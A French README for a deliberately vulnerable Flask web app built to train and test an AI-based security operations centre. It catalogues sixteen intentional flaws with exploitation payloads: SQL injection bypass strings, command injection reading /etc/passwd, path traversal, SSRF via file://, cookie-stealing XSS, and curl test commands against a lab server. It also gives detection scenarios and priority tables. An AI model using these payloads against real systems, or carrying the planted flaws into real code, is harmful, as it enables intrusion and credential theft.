# 🔴 Vulnérabilités Intentionnelles - FileTransferLike

⚠️ **ATTENTION**: Cette application contient des vulnérabilités INTENTIONNELLES à des fins de formation et de test SOC. **NE JAMAIS DÉPLOYER EN PRODUCTION**.

## Liste des Vulnérabilités Implémentées

### 1. **Clé Secrète Faible** (CWE-798)
- **Localisation**: `app.secret_key = 'super_secret_key_123'`
- **Impact**: Prédiction de sessions, usurpation d'identité
- **Exploitation**: Déchiffrer les cookies de session Flask

### 2. **Mode Debug Activé en Production** (CWE-489)
- **Localisation**: `app.config['DEBUG'] = True`
- **Impact**: Divulgation d'informations sensibles, exécution de code
- **Exploitation**: Accès au débogueur interactif Werkzeug

### 3. **Injection SQL** (CWE-89)
- **Localisation**: Route `/login` - Concaténation directe de strings
- **Impact**: Lecture/modification de base de données, bypass d'authentification
- **Exploitation**: 
  ```
  username: admin' OR '1'='1' --
  password: n'importe quoi
  ```

### 4. **Divulgation d'Informations Sensibles** (CWE-209)
- **Localisation**: Messages d'erreur détaillés dans `/login`
- **Impact**: Révélation de la structure de la base de données
- **Exploitation**: Erreurs SQL affichent les requêtes complètes

### 5. **Politique de Mot de Passe Faible** (CWE-521)
- **Localisation**: Route `/register` - Aucune validation
- **Impact**: Comptes facilement compromissables
- **Exploitation**: Créer un compte avec mot de passe "1"

### 6. **Stockage de Mots de Passe en Clair** (CWE-256)
- **Localisation**: Base de données - Passwords non hachés
- **Impact**: Compromission totale en cas de fuite
- **Exploitation**: Accès direct à la DB pour voir tous les mots de passe

### 7. **Path Traversal** (CWE-22)
- **Localisation**: Route `/upload` - Paramètre `custom_filename`
- **Impact**: Écriture de fichiers n'importe où sur le système
- **Exploitation**: 
  ```
  custom_filename: ../../../etc/malicious.txt
  ```

### 8. **Upload de Fichiers Non Restreint** (CWE-434)
- **Localisation**: Aucune validation du type de fichier
- **Impact**: Upload de webshells, fichiers malveillants
- **Exploitation**: Uploader un fichier .php, .sh, .exe

### 9. **Insecure Direct Object Reference (IDOR)** (CWE-639)
- **Localisation**: Route `/file/<file_id>`
- **Impact**: Accès à des fichiers d'autres utilisateurs
- **Exploitation**: 
  ```
  GET /file/1
  GET /file/2  (fichiers d'autres utilisateurs)
  ```

### 10. **Injection de Commandes** (CWE-78)
- **Localisation**: Route `/ping`
- **Impact**: Exécution de commandes système arbitraires
- **Exploitation**:
  ```
  /ping?host=localhost; cat /etc/passwd
  /ping?host=localhost && whoami
  ```

### 11. **Server-Side Request Forgery (SSRF)** (CWE-918)
- **Localisation**: Route `/fetch`
- **Impact**: Accès au réseau interne, scan de ports
- **Exploitation**:
  ```
  /fetch?url=http://localhost:8000/debug/users
  /fetch?url=file:///etc/passwd
  ```

### 12. **Cross-Site Scripting (XSS)** (CWE-79)
- **Localisation**: Route `/search` - Reflected XSS
- **Impact**: Vol de cookies, redirection malveillante
- **Exploitation**:
  ```
  /search?q=<script>alert(document.cookie)</script>
  ```

### 13. **Endpoint de Debug Exposé** (CWE-215)
- **Localisation**: Route `/debug/users`
- **Impact**: Divulgation de tous les utilisateurs et mots de passe
- **Exploitation**: `GET /debug/users` (aucune auth requise)

### 14. **Contrôle d'Accès Manquant** (CWE-862)
- **Localisation**: Route `/admin`
- **Impact**: Accès aux fonctions admin sans privilèges
- **Exploitation**: N'importe quel utilisateur connecté peut accéder

### 15. **Mass Assignment / Privilege Escalation** (CWE-915)
- **Localisation**: Route `/profile/update`
- **Impact**: Élévation de privilèges, modification du rôle
- **Exploitation**:
  ```json
  POST /profile/update
  {"role": "admin", "api_key": "new_key"}
  ```

### 16. **Exposition du Service** (CWE-200)
- **Localisation**: `app.run(debug=True, host='0.0.0.0')`
- **Impact**: Application accessible depuis l'extérieur en mode debug
- **Exploitation**: Accès au debugger depuis n'importe quelle IP

## Scénarios de Test pour IA SOC

### Scénario 1: Détection d'Injection SQL
1. Tentatives multiples de login avec payloads SQL
2. Patterns suspects dans les logs: `'OR'`, `--`, `UNION SELECT`
3. Priorité: **CRITIQUE**

### Scénario 2: Scan de Vulnérabilités
1. Détection de scans nmap/nikto
2. Requêtes vers endpoints inhabituels (/debug/*, /admin)
3. Priorité: **MOYENNE**

### Scénario 3: Exploitation SSRF
1. Requêtes vers IPs internes (192.168.x.x, 127.0.0.1)
2. Accès à des services non publics
3. Priorité: **HAUTE**

### Scénario 4: Upload de Fichiers Malveillants
1. Upload de fichiers .sh, .php avec contenu suspect
2. Tentatives de path traversal (../)
3. Priorité: **HAUTE**

### Scénario 5: Tentatives d'Élévation de Privilèges
1. Requêtes POST vers /profile/update avec "role": "admin"
2. Accès non autorisé à /admin
3. Priorité: **CRITIQUE**

## Utilisation pour Tests SOC

```bash
# 1. Lancer l'architecture
cd Conteneur_Architecture
docker compose up --build

# 2. Se connecter à un PC client
docker exec -it pc1 bash

# 3. Tester les vulnérabilités
# SQL Injection
curl -X POST http://getmynote-server:8000/login \
  -d "username=admin' OR '1'='1' --&password=test"

# Command Injection
curl "http://getmynote-server:8000/ping?host=localhost;whoami"

# XSS
curl "http://getmynote-server:8000/search?q=<script>alert('XSS')</script>"

# SSRF
curl "http://getmynote-server:8000/fetch?url=http://localhost:8000/debug/users"

# 4. L'IA SOC devrait détecter et prioriser ces attaques
```

## Métriques de Priorisation pour l'IA

| Vulnérabilité | Sévérité CVSS | Impact | Priorité SOC |
|---------------|---------------|---------|--------------|
| SQL Injection | 9.8 | Critique | P1 |
| Command Injection | 9.8 | Critique | P1 |
| Privilege Escalation | 8.8 | Haute | P1 |
| SSRF | 8.6 | Haute | P2 |
| XSS | 7.2 | Moyenne | P2 |
| IDOR | 7.5 | Haute | P2 |
| Upload Non Restreint | 8.1 | Haute | P2 |
| Info Disclosure | 5.3 | Moyenne | P3 |

---
**Date de création**: Janvier 2026  
**Contexte**: Projet M2 - Formation SOC IA
